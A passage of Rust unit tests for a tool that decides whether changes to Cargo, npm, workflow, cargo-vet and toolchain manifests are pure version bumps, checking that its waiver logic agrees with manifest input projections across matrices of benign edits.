        assert!(is_vet_config("sub/supply-chain/config.toml"));
        assert!(!is_vet_config("supply-chain/imports.lock"));
        assert!(!is_vet_config("supply-chain/audits.toml"));
        assert!(!is_vet_config("config.toml"));
        assert!(!is_vet_config("my-supply-chain/config.toml"));

        for p in [
            "rust-toolchain.toml",
            "spec-spine.toml",
            "supply-chain/config.toml",
        ] {
            assert!(is_dependency_manifest(p), "{p}");
        }
        assert!(!is_dependency_manifest("supply-chain/imports.lock"));
    }

    #[test]
    fn waiver_mixes_pin_files_with_manifests() {
        let cargo = fc(
            "Cargo.toml",
            "[dependencies]\nclap = \"4.6.7\"\n",
            "[dependencies]\nclap = \"4.6.9\"\n",
        );
        let vet = fc(
            "supply-chain/config.toml",
            VET,
            &VET.replace("4.6.7", "4.6.9"),
        );
        let toolchain = fc(
            "rust-toolchain.toml",
            TOOLCHAIN,
            &TOOLCHAIN.replace("1.92.0", "1.100.1"),
        );
        let engine = fc(
            "spec-spine.toml",
            ENGINE,
            &ENGINE.replace("=0.32.0", "=0.33.0"),
        );
        let all = [cargo.clone(), vet, toolchain, engine];
        assert!(dependency_only_waiver(&all).is_some());

        // One pin file with one other edit sinks the whole waiver.
        let bad = fc("spec-spine.toml", ENGINE, &ENGINE.replace("true", "false"));
        assert!(dependency_only_waiver(&[cargo.clone(), bad]).is_none());
        // The imported-audit record is not a pin file.
        let imports = fc("supply-chain/imports.lock", "a = 1\n", "a = 2\n");
        assert!(dependency_only_waiver(&[cargo, imports]).is_none());
    }

    // ===== dispatch =====

    #[test]
    fn waiver_requires_all_files_to_qualify() {
        let bump = fc(
            "apps/api/package.json",
            r#"{"dependencies":{"a":"1"}}"#,
            r#"{"dependencies":{"a":"2"}}"#,
        );
        let other = fc("src/lib.rs", "x", "y");
        assert!(dependency_only_waiver(std::slice::from_ref(&bump)).is_some());
        assert!(dependency_only_waiver(&[bump.clone(), other]).is_none());
        assert!(dependency_only_waiver(&[]).is_none());

        let created = FileContents {
            path: "package.json".to_string(),
            base: None,
            head: Some(r#"{"dependencies":{"a":"1"}}"#.to_string()),
        };
        assert!(dependency_only_waiver(&[created]).is_none());
    }

    #[test]
    fn waiver_mixes_manifest_classes() {
        let npm = fc(
            "package.json",
            r#"{"dependencies":{"a":"1"}}"#,
            r#"{"dependencies":{"a":"2"}}"#,
        );
        let cargo = fc(
            "crate-a/Cargo.toml",
            "[dependencies]\nserde = \"1.0.0\"\n",
            "[dependencies]\nserde = \"1.0.1\"\n",
        );
        let wf = fc(
            ".github/workflows/ci.yml",
            "jobs:\n  b:\n    steps:\n      - uses: actions/checkout@v4\n",
            "jobs:\n  b:\n    steps:\n      - uses: actions/checkout@v5\n",
        );
        assert!(dependency_only_waiver(&[npm, cargo, wf]).is_some());
    }

    #[test]
    fn manifest_path_shapes() {
        assert!(is_package_json("package.json"));
        assert!(is_package_json("apps/api/package.json"));
        assert!(!is_package_json("apps/api/package.json5"));
        assert!(!is_package_json("not-package.json/file.ts"));

        assert!(is_cargo_toml("Cargo.toml"));
        assert!(is_cargo_toml("crates/core/Cargo.toml"));
        assert!(!is_cargo_toml("Cargo.lock"));

        assert!(is_workflow_yaml(".github/workflows/ci.yml"));
        assert!(is_workflow_yaml(".github/workflows/nested/x.yaml"));
        assert!(is_workflow_yaml("sub/.github/workflows/ci.yml"));
        assert!(!is_workflow_yaml(".github/dependabot.yml"));
        assert!(!is_workflow_yaml("docs/workflows/ci.yml"));

        assert!(is_dependency_manifest("Cargo.toml"));
        assert!(is_dependency_manifest("x/package.json"));
        assert!(is_dependency_manifest(".github/workflows/ci.yml"));
        assert!(!is_dependency_manifest("src/lib.rs"));
    }

    // ── spec 192: the input projections agree with the waivers ────────────

    const CARGO_BASE: &str = r#"[workspace]
members = ["a"]

[workspace.dependencies]
serde = "1.0.200"
tokio = { version = "1.40", features = ["rt"] }
local = { path = "crates/local" }

[dependencies]
base64 = "0.22.0"

[target.'cfg(unix)'.dependencies]
libc = { version = "0.2.150", default-features = false }

[profile.release]
lto = true
"#;

    fn cargo_cases() -> Vec<(&'static str, String, bool)> {
        vec![
            ("no change at all", CARGO_BASE.to_string(), true),
            (
                "a bare-string bump",
                CARGO_BASE.replace("0.22.0", "0.22.1"),
                true,
            ),
            (
                "a workspace table version bump",
                CARGO_BASE.replace("\"1.40\"", "\"1.41\""),
                true,
            ),
            (
                "a target table version bump",
                CARGO_BASE.replace("0.2.150", "0.2.151"),
                true,
            ),
            (
                "a reformat",
                CARGO_BASE.replace("serde = \"1.0.200\"", "serde   =   \"1.0.200\" # pinned"),
                true,
            ),
            (
                "an added dependency",
                CARGO_BASE.replace("base64 = \"0.22.0\"", "base64 = \"0.22.0\"\nhex = \"0.4\""),
                false,
            ),
            (
                "a removed dependency",
                CARGO_BASE.replace("base64 = \"0.22.0\"\n", ""),
                false,
            ),
            (
                "a shape flip",
                CARGO_BASE.replace("base64 = \"0.22.0\"", "base64 = { version = \"0.22.0\" }"),
                false,
            ),
            (
                "a changed feature",
                CARGO_BASE.replace("[\"rt\"]", "[\"rt\", \"macros\"]"),
                false,
            ),
            (
                "an added version field",
                CARGO_BASE.replace(
                    "{ path = \"crates/local\" }",
                    "{ path = \"crates/local\", version = \"0.1\" }",
                ),
                false,
            ),
            (
                "a path edit",
                CARGO_BASE.replace("crates/local", "crates/other"),
                false,
            ),
            (
                "a changed default-features",
                CARGO_BASE.replace("default-features = false", "default-features = true"),
                false,
            ),
            (
                "a change outside every dependency table",
                CARGO_BASE.replace("lto = true", "lto = false"),
                false,
            ),
            (
                "a changed member list",
                CARGO_BASE.replace("[\"a\"]", "[\"a\", \"b\"]"),
                false,
            ),
        ]
    }

    /// Spec 192 3.2, both directions: a change the cargo waiver forgives leaves
    /// the input projection alone, and a change to the projection refuses it.
    #[test]
    fn the_cargo_input_projection_and_the_cargo_waiver_agree() {
        use crate::manifest::cargo_input_projection as proj;
        let base_proj = proj(CARGO_BASE).expect("the base fixture parses");
        for (label, head, waived) in cargo_cases() {
            assert_eq!(
                cargo_dependency_only_change(CARGO_BASE, &head),
                waived,
                "{label}: the waiver disagrees with the matrix"
            );
            let head_proj = proj(&head).expect("the head fixture parses");
            assert_eq!(
                base_proj == head_proj,
                waived,
                "{label}: waived={waived} but projection-unchanged={}",
                base_proj == head_proj
            );
        }
    }

    const NPM_BASE: &str = r#"{
  "name": "app",
  "version": "1.0.0",
  "scripts": { "build": "tsc" },
  "dependencies": { "react": "^18.2.0", "local": { "nested": true } },
  "devDependencies": { "typescript": "5.4.0" },
  "engines": { "node": ">=20" }
}
"#;

    fn npm_cases() -> Vec<(&'static str, String, bool)> {
        vec![
            ("no change at all", NPM_BASE.to_string(), true),
            (
                "a dependency bump",
                NPM_BASE.replace("^18.2.0", "^18.3.1"),
                true,
            ),
            (
                "a devDependency bump",
                NPM_BASE.replace("5.4.0", "5.5.0"),
                true,
            ),
            (
                "a reformat",
                NPM_BASE.replace("\"name\": \"app\",", "\"name\":\"app\","),
                true,
            ),
            (
                "an added dependency",
                NPM_BASE.replace("\"^18.2.0\",", "\"^18.2.0\", \"zod\": \"3\","),
                false,
            ),
            (
                "a removed dependency",
                NPM_BASE.replace("\"typescript\": \"5.4.0\"", ""),
                false,
            ),
            ("a scripts edit", NPM_BASE.replace("tsc", "tsc -b"), false),
            ("an engines edit", NPM_BASE.replace(">=20", ">=22"), false),
            (
                "a non-string specifier change",
                NPM_BASE.replace("\"nested\": true", "\"nested\": false"),
                false,
            ),
            (
                "a string to object flip",
                NPM_BASE.replace("\"^18.2.0\"", "{ \"v\": \"^18.2.0\" }"),
                false,
            ),
        ]
    }

    /// Spec 192 3.2 for npm, both directions.
    #[test]
    fn the_npm_input_projection_and_the_npm_waiver_agree() {
        use crate::manifest::npm_input_projection as proj;
        let base_proj = proj(NPM_BASE).expect("the base fixture parses");
        for (label, head, waived) in npm_cases() {
            assert_eq!(
                dependency_only_change(NPM_BASE, &head),
                waived,
                "{label}: the waiver disagrees with the matrix"
            );
            let head_proj = proj(&head).expect("the head fixture parses");
            assert_eq!(
                base_proj == head_proj,
                waived,
                "{label}: waived={waived} but projection-unchanged={}",
                base_proj == head_proj
            );
        }
    }

    /// The one permitted disagreement (spec 192 3.2), pinned: a key named like
    /// a dependency table whose value is not a table or object. The waiver
    /// refuses any change involving it, even none, and the projection keeps it
    /// verbatim, so an edit to it still moves the projection. Both fail closed.
    #[test]
    fn a_non_table_dependency_key_is_refused_by_both() {
        use crate::manifest::{cargo_input_projection, npm_input_projection};
        let cargo = "[package]\nname = \"a\"\ndependencies = \"x\"\n";
        let cargo_edit = cargo.replace("\"x\"", "\"y\"");
        assert!(!cargo_dependency_only_change(cargo, cargo));
        assert!(!cargo_dependency_only_change(cargo, &cargo_edit));
        assert_ne!(
            cargo_input_projection(cargo),
            cargo_input_projection(&cargo_edit)
        );
        let npm = r#"{"name": "a", "dependencies": "x"}"#;
        let npm_edit = npm.replace("\"x\"", "\"y\"");
        assert!(!dependency_only_change(npm, &npm_edit));
        assert_ne!(npm_input_projection(npm), npm_input_projection(&npm_edit));
    }

    /// Spec 192 3.1: an unparseable manifest has no projection, so the fold
    /// site falls back to raw bytes and any edit moves its digest.
    #[test]
    fn an_unparseable_manifest_has_no_input_projection() {
        use crate::manifest::{cargo_input_projection, npm_input_projection};
        assert_eq!(cargo_input_projection("[package\nname ="), None);
        assert_eq!(cargo_input_projection("= 1"), None);
        assert_eq!(npm_input_projection("{ not json"), None);
        assert_eq!(npm_input_projection("[1, 2]"), None);
    }
}
